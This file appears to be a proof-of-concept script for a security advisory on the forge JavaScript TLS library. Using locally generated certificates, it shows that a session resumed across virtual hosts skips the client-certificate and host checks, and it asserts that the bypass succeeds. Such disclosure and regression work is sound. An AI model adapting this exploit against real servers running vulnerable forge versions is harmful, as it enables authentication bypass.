// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-w9q8-q27m-pgqx
//
// @inanna-malick
//
// Regression tests: tests/unit/tls.js ("session resumption checks").
// They also cover GHSA-wh4r-fjr5-fj52.
//
// Run: node tests/pocs/ghsa-w9q8-q27m-pgqx.js

'use strict';
const assert = require('node:assert');
const crypto = require('node:crypto');
const forge = require('../..');

function ownerSetup() {
  const mkKey = () => crypto.generateKeyPairSync('rsa', {
    modulusLength: 2048,
    publicKeyEncoding: {type: 'spki', format: 'pem'},
    privateKeyEncoding: {type: 'pkcs1', format: 'pem'}
  });
  const caK = mkKey(), srvAK = mkKey(), srvBK = mkKey(), cliK = mkKey();
  const signCert = (serial, cn, pubPem, isCa) => {
    const c = forge.pki.createCertificate();
    c.publicKey = forge.pki.publicKeyFromPem(pubPem);
    c.serialNumber = serial;
    c.validity.notBefore = new Date('2025-01-01T00:00:00Z');
    c.validity.notAfter = new Date('2030-01-01T00:00:00Z');
    c.setSubject([{name: 'commonName', value: cn}]);
    c.setIssuer([{name: 'commonName', value: 'Test CA'}]);
    c.setExtensions([{name: 'basicConstraints', cA: isCa, critical: true}]);
    c.sign(forge.pki.privateKeyFromPem(caK.privateKey), forge.md.sha256.create());
    return forge.pki.certificateToPem(c);
  };
  return {
    caPem: signCert('01', 'Test CA', caK.publicKey, true),
    hostA: {cert: signCert('02', 'a.example.com', srvAK.publicKey, false), key: srvAK.privateKey},
    hostB: {cert: signCert('03', 'b.example.com', srvBK.publicKey, false), key: srvBK.privateKey},
    alice: {cert: signCert('04', 'alice', cliK.publicKey, false), key: cliK.privateKey},
    clientCache: forge.tls.createSessionCache(),
    serverCache: forge.tls.createSessionCache()
  };
}

function connectPair(pub, virtualHost, sendClientCert) {
  const end = {}, res = {errors: []};
  end.client = forge.tls.createConnection({
    server: false,
    caStore: [pub.caPem],
    sessionCache: pub.clientCache,
    virtualHost: virtualHost,
    verify: (c, vfd, depth, certs) =>
      vfd === true && (depth > 0 || certs[0].subject.getField('CN').value === virtualHost),
    getCertificate: sendClientCert ? () => pub.alice.cert : null,
    getPrivateKey: sendClientCert ? () => pub.alice.key : null,
    connected: c => {
      res.clientConnected = true;
      res.resuming = c.session.resuming;
      res.clientPeerCn = c.peerCertificate && c.peerCertificate.subject.getField('CN').value;
    },
    tlsDataReady: c => end.server.process(c.tlsData.getBytes()),
    dataReady: c => c.data.getBytes(),
    closed: () => {},
    error: (c, e) => res.errors.push(e.message)
  });
  end.server = forge.tls.createConnection({
    server: true,
    caStore: [pub.caPem],
    sessionCache: pub.serverCache,
    verifyClient: true,
    getCertificate: (c, hint) => (hint && hint[0] === 'b.example.com') ? pub.hostB.cert : pub.hostA.cert,
    getPrivateKey: c => (c.session.extensions.server_name.serverNameList[0] === 'b.example.com') ? pub.hostB.key : pub.hostA.key,
    connected: c => {
      res.serverConnected = true;
      res.serverPeerCn = c.peerCertificate && c.peerCertificate.subject.getField('CN').value;
    },
    tlsDataReady: c => end.client.process(c.tlsData.getBytes()),
    dataReady: c => c.data.getBytes(),
    closed: () => {},
    error: (c, e) => res.errors.push(e.message)
  });
  end.client.handshake();
  end.client.close();
  end.server.close();
  return res;
}

const pub = ownerSetup();
const ctrl = connectPair(pub, 'a.example.com', true);
assert.strictEqual(ctrl.resuming, false);
assert.strictEqual(ctrl.clientPeerCn, 'a.example.com');
assert.strictEqual(ctrl.serverPeerCn, 'alice');
console.log('[control] full handshake a.example.com -> resuming=' + ctrl.resuming +
  ' clientPeerCn=' + ctrl.clientPeerCn + ' serverPeerCn=' + ctrl.serverPeerCn);

const wit = connectPair(pub, 'b.example.com', false);
assert.strictEqual(wit.clientConnected, true);
assert.strictEqual(wit.serverConnected, true);
assert.strictEqual(wit.resuming, true);
console.log('[witness] cross-host b.example.com (no client cert) -> resuming=' + wit.resuming +
  ' clientConnected=' + wit.clientConnected + ' serverConnected=' + wit.serverConnected +
  ' clientPeerCn=' + wit.clientPeerCn + ' serverPeerCn=' + wit.serverPeerCn);
